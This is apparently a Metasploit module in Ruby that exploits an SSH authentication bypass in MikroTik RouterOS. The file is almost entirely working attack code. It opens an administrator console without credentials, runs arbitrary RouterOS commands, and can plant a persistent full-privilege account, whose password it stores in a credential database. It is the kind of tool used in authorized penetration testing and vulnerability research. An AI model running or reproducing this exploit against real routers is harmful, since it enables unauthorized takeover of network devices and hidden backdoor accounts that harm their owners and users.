# frozen_string_literal: true

##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

require 'msf/core/exploit/remote/ssh/mikrotrick'
require 'msf/core/exploit/remote/ssh/mikrotrick/account_recovery'
require 'metasploit/framework/data_service/remote/http/error'

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::SSH
  include Msf::Auxiliary::Report
  prepend Msf::Exploit::Remote::AutoCheck

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'MikroTik RouterOS MikroTrick SSH Authentication Bypass',
        'Description' => %q{
          This module chains a pre-authentication SSH rekey state error with
          a crafted-username privilege escalation to open a full-administrator
          RouterOS console without credentials. It can execute native RouterOS
          commands or create a persistent full-privilege account. RouterOS
          6.49.21, 7.23.4, 7.24.2, and 7.25beta3 contain the fixes. The check
          executes a read-only RouterOS command through the exploited console.
          The account-creation action leaves the requested account on the router.
        },
        'Author' => [
          'CERT Polska', # Vulnerability discovery and disclosure
          'DigiProSec', # Public exploit and protocol research
          'bwatters-r7' # Metasploit module
        ],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2026-67279'],
          ['CVE', '2026-86060'],
          ['URL', 'https://mikrotik.com/supportsec/september-2026-vulnerability/'],
          ['URL', 'https://cert.pl/en/posts/2026/09/vulnerabilities-in-mikrotik-routeros-actively-exploited/'],
          ['URL', 'https://github.com/digiprosec/MicroTrick/blob/c6791b243ad89902ee270f9a96cfcb04bea9d432/poc_mikrotrick.py']
        ],
        'DisclosureDate' => '2026-09-03',
        'Actions' => [
          ['Execute', { 'Description' => 'Execute a native RouterOS command' }],
          ['AddUser', { 'Description' => 'Create a full-privilege RouterOS account' }]
        ],
        'DefaultAction' => 'Execute',
        'DefaultOptions' => { 'SSH_TIMEOUT' => 20 },
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'SideEffects' => [IOC_IN_LOGS, CONFIG_CHANGES],
          'Reliability' => [REPEATABLE_SESSION]
        }
      )
    )

    register_options([
      OptString.new('CMD', [true, 'Native, single-line RouterOS command or script', '/system resource print without-paging'], conditions: %w[ACTION == Execute]),
      OptString.new('NEW_USERNAME', [false, 'Account to create; a realistic username is generated when unset'], conditions: %w[ACTION == AddUser]),
      OptString.new('NEW_PASSWORD', [false, 'Password for the new account; a random password is generated when unset'], conditions: %w[ACTION == AddUser])
    ])
    register_advanced_options([
      OptPath.new('SSHKnownHostsFile', [false, 'OpenSSH known_hosts file used to require a trusted SSH host key; unset uses Framework defaults']),
      OptBool.new('ResolvePendingAccount', [false, 'Mark the saved AddUser attempt resolved after manual reconciliation; does not alter the router or create an account', false], conditions: %w[ACTION == AddUser])
    ])
  end

  def validate
    super
    errors = {}
    errors['SSH_TIMEOUT'] = 'Must be greater than zero' unless datastore['SSH_TIMEOUT'].to_i.positive?
    if action.name == 'Execute' && datastore['CMD'].to_s.match?(/[\x00\r\n]/)
      errors['CMD'] = 'Use a single line with semicolons between RouterOS commands'
    end
    raise Msf::OptionValidateError, errors unless errors.empty?
  end

  def check
    return Exploit::CheckCode::Unknown('SSH_TIMEOUT must be greater than zero') unless datastore['SSH_TIMEOUT'].to_i.positive?

    close_console
    establish_console
    Exploit::CheckCode::Vulnerable("Executed a RouterOS command without authentication; version #{@routeros_version}")
  rescue Msf::Exploit::Remote::SSH::Mikrotrick::Rejected => e
    close_console
    Exploit::CheckCode::Safe(e.message)
  rescue Net::SSH::Exception, Rex::ConnectionError, Timeout::Error, IOError, SystemCallError => e
    elog('MikroTrick vulnerability check failed', error: e)
    close_console
    Exploit::CheckCode::Unknown("Could not establish the RouterOS console: #{e.message}")
  end

  def run
    fail_with(Failure::BadConfig, 'SSH_TIMEOUT must be greater than zero') unless datastore['SSH_TIMEOUT'].to_i.positive?
    return add_user if action.name == 'AddUser' && datastore['ResolvePendingAccount']

    establish_console unless @console && @console_target == console_target
    case action.name
    when 'Execute'
      output = @console.execute(datastore['CMD'])
      print_good("RouterOS command completed#{output.empty? ? ' without output' : ":\n#{output}"}")
    when 'AddUser'
      add_user
    end
  rescue Msf::Exploit::Remote::SSH::Mikrotrick::Rejected => e
    fail_with(Failure::NotVulnerable, "The RouterOS SSH exploit was rejected: #{e.message}")
  rescue Msf::Exploit::Remote::SSH::Mikrotrick::UnexpectedReply => e
    fail_with(Failure::UnexpectedReply, "The RouterOS console returned unexpected output: #{e.message}")
  rescue Net::SSH::HostKeyUnknown, Net::SSH::HostKeyMismatch => e
    fail_with(Failure::BadConfig, "SSH host-key verification failed: #{e.message}; verify SSHKnownHostsFile against a trusted copy of the router's key")
  rescue Timeout::Error => e
    elog('MikroTrick operation timed out', error: e)
    fail_with(Failure::TimeoutExpired, 'The RouterOS SSH operation timed out; increase SSH_TIMEOUT if needed')
  rescue Net::SSH::Exception, Rex::ConnectionError, IOError, SystemCallError => e
    elog('MikroTrick SSH operation failed', error: e)
    fail_with(Failure::Unreachable, "The RouterOS SSH operation failed: #{e.message}")
  ensure
    close_console
  end

  def cleanup
    close_console
    super
  end

  def establish_console
    close_console
    @console = Msf::Exploit::Remote::SSH::Mikrotrick.new(rhost, options: ssh_options, timeout: datastore['SSH_TIMEOUT'].to_i)
    @console.connect!
    marker = Rex::Text.rand_text_alpha(18)
    output = @console.execute(":put (#{ros_quote(marker)} . [/system resource get version] . #{ros_quote(marker)})")
    version = output.lines.map(&:strip).filter_map { |line| line[/\A#{marker}([0-9]+\.[0-9]+(?:\.[0-9]+)?(?:(?:beta|rc)[0-9]+)?)(?: [^\r\n]*)?#{marker}\z/, 1] }.first
    raise Msf::Exploit::Remote::SSH::Mikrotrick::UnexpectedReply, 'The read-only version command returned no marked version' unless version

    @routeros_version = Rex::Version.new(version)
    @console_target = console_target
    report_service(host: rhost, port: rport, proto: 'tcp', name: 'ssh', info: "MikroTik RouterOS #{@routeros_version}")
    report_vuln(host: rhost, port: rport, proto: 'tcp', name: name, refs: references, info: "Unauthenticated RouterOS #{@routeros_version} command execution")
  end

  def ssh_options
    options = ssh_client_defaults.merge(port: rport)
    if datastore['SSHKnownHostsFile'].present?
      options.merge!(verify_host_key: :always, user_known_hosts_file: [datastore['SSHKnownHostsFile']], global_known_hosts_file: [])
    end
    options[:verbose] = :debug if datastore['SSH_DEBUG']
    options
  end

  def console_target
    [rhost, rport, datastore['SSH_TIMEOUT'], datastore['SSHKnownHostsFile']]
  end

  def ros_quote(value)
    Msf::Exploit::Remote::SSH::Mikrotrick.quote(value)
  end

  def add_user
    account_recovery.synchronize do |recovery|
      records = recovery.read
      account = records.find { |record| record['status'] == 'pending' }

      if datastore['ResolvePendingAccount']
        fail_with(Failure::BadConfig, 'There is no pending account attempt to resolve') unless account

        account_status(account, 'resolved', recovery, records)
        print_status("Marked account attempt #{account['username'].inspect} resolved; recovery details remain in #{recovery.path}")
        next
      end

      if account
        print_account_recovery(account, recovery.path)
        case pending_account_state(account)
        when 'owned'
          report_created_account(account, recovery.path, recovered: true)
          account_status(account, 'created', recovery, records)
          next
        when 'absent'
          print_status("Retrying the saved account attempt for #{account['username'].inspect}")
        else
          fail_with(Failure::BadConfig, 'The pending account name belongs to an account without the saved ownership marker; reconcile it manually, then run with ResolvePendingAccount true')
        end
      else
        account = {
          'host' => rhost, 'port' => rport,
          'username' => datastore['NEW_USERNAME'].presence || Faker::Internet.username(specifier: 8..16),
          'password' => datastore['NEW_PASSWORD'].presence || Rex::Text.rand_text_alphanumeric(24),
          'token' => Rex::Text.rand_text_hex(32), 'status' => 'pending'
        }
        records << account
        recovery.write(records)
        print_account_recovery(account, recovery.path)
      end

      create_account(account, recovery, records)
    end
  rescue Msf::Exploit::Remote::SSH::Mikrotrick::AccountRecovery::Error => e
    elog('MikroTrick account recovery failed', error: e)
    fail_with(Failure::BadConfig, "Could not manage the account recovery record: #{e.message}")
  end

  def account_recovery
    Msf::Exploit::Remote::SSH::Mikrotrick::AccountRecovery.new(
      directory: File.join(Msf::Config.local_directory, 'mikrotrick'), host: rhost, port: rport
    )
  end

  def account_status(account, status, recovery, records)
    previous = account['status']
    account['status'] = status
    recovery.write(records)
  rescue Msf::Exploit::Remote::SSH::Mikrotrick::AccountRecovery::Error
    account['status'] = previous
    raise
  end

  def account_selector(account)
    "name=#{ros_quote(account['username'])} and comment=#{ros_quote(account['token'])}"
  end

  def print_account_recovery(account, path)
    print_status("Account #{account['username'].inspect} recovery details: #{path}")
    print_status("Remove it when finished with: /user remove [find where #{account_selector(account)}]")
  end

  def pending_account_state(account)
    marker = Rex::Text.rand_text_alpha(18)
    states = %w[absent owned conflict].to_h { |state| [state, "#{marker}#{state}"] }
    command = ":if ([:len [/user find where name=#{ros_quote(account['username'])}]] = 0) do={:put #{ros_quote(states['absent'])}} else={:if ([:len [/user find where #{account_selector(account)} and group=full]] = 1) do={:put #{ros_quote(states['owned'])}} else={:put #{ros_quote(states['conflict'])}}}"
    output = @console.execute(command).lines.map(&:strip)
    state = states.find { |_name, value| output.include?(value) }&.first
    raise Msf::Exploit::Remote::SSH::Mikrotrick::UnexpectedReply, 'RouterOS did not confirm the pending account state' unless state

    state
  end

  def create_account(account, recovery, records)
    creation_confirmed = false
    username = account['username']
    password = account['password']
    marker = Rex::Text.rand_text_alpha(18)
    created = "#{marker}created"
    exists = "#{marker}exists"
    # The random comment lets a later run distinguish this account from an
    # unrelated account that happens to have the same name after a lost reply.
    command = ":if ([:len [/user find where name=#{ros_quote(username)}]] != 0) do={:put #{ros_quote(exists)}} else={/user add name=#{ros_quote(username)} group=full password=#{ros_quote(password)} comment=#{ros_quote(account['token'])}; :put #{ros_quote(created)}}"
    output = @console.execute(command).lines.map(&:strip)
    if output.include?(exists)
      account_status(account, 'exists', recovery, records)
      fail_with(Failure::BadConfig, "The RouterOS account #{username.inspect} already exists; select another NEW_USERNAME")
    end
    raise Msf::Exploit::Remote::SSH::Mikrotrick::UnexpectedReply, 'RouterOS did not confirm account creation' unless output.include?(created)

    creation_confirmed = true
    # An interrupted report must leave the attempt pending so another run
    # recovers this account before considering any new account options.
    report_created_account(account, recovery.path)
    account_status(account, 'created', recovery, records)
  ensure
    if account['status'] == 'pending'
      status = creation_confirmed ? 'Account creation was confirmed, but completion is not recorded' : 'Account creation is unconfirmed'
      print_warning("#{status}; the next AddUser run will reconcile #{username.inspect} using #{recovery.path}")
    end
  end

  def report_created_account(account, recovery_path, recovered: false)
    print_good("#{recovered ? 'Recovered' : 'Created'} full-privilege RouterOS account #{account['username'].inspect} with password #{account['password'].inspect}")
    print_status("Remove it when finished with: /user remove [find where #{account_selector(account)}]")
    unless active_db?
      print_warning("The credential database is inactive; account details are saved in #{recovery_path}")
      return
    end

    login = create_credential_and_login(
      address: rhost, port: rport, service_name: 'ssh', protocol: 'tcp',
      workspace_id: myworkspace_id, origin_type: :service, module_fullname: fullname,
      username: account['username'], private_data: account['password'], private_type: :password,
      status: Metasploit::Model::Login::Status::UNTRIED,
      proof: "Created RouterOS full-group account through MikroTrick on #{@routeros_version}; ordinary SSH login has not been tested"
    )
    if login
      print_status('Recorded the account credentials with an untried SSH login')
    else
      print_warning("The credential database did not confirm recording the account; recovery details: #{recovery_path}")
    end
  rescue ActiveRecord::ActiveRecordError, Metasploit::Framework::DataService::Remote::HttpError, Rex::ConnectionError, IOError, SystemCallError, RuntimeError => e
    elog('Recording MikroTrick account credentials failed', error: e)
    print_warning("Could not record the account in the credential database; recovery details: #{recovery_path}")
  end

  def close_console
    console = @console
    @console = nil
    @console_target = nil
    console&.close
  rescue Net::SSH::Exception, Rex::ConnectionError, IOError, SystemCallError => e
    elog('Closing the MikroTrick SSH console failed', error: e)
    vprint_warning("Could not close the RouterOS SSH console: #{e.message}")
  end
end
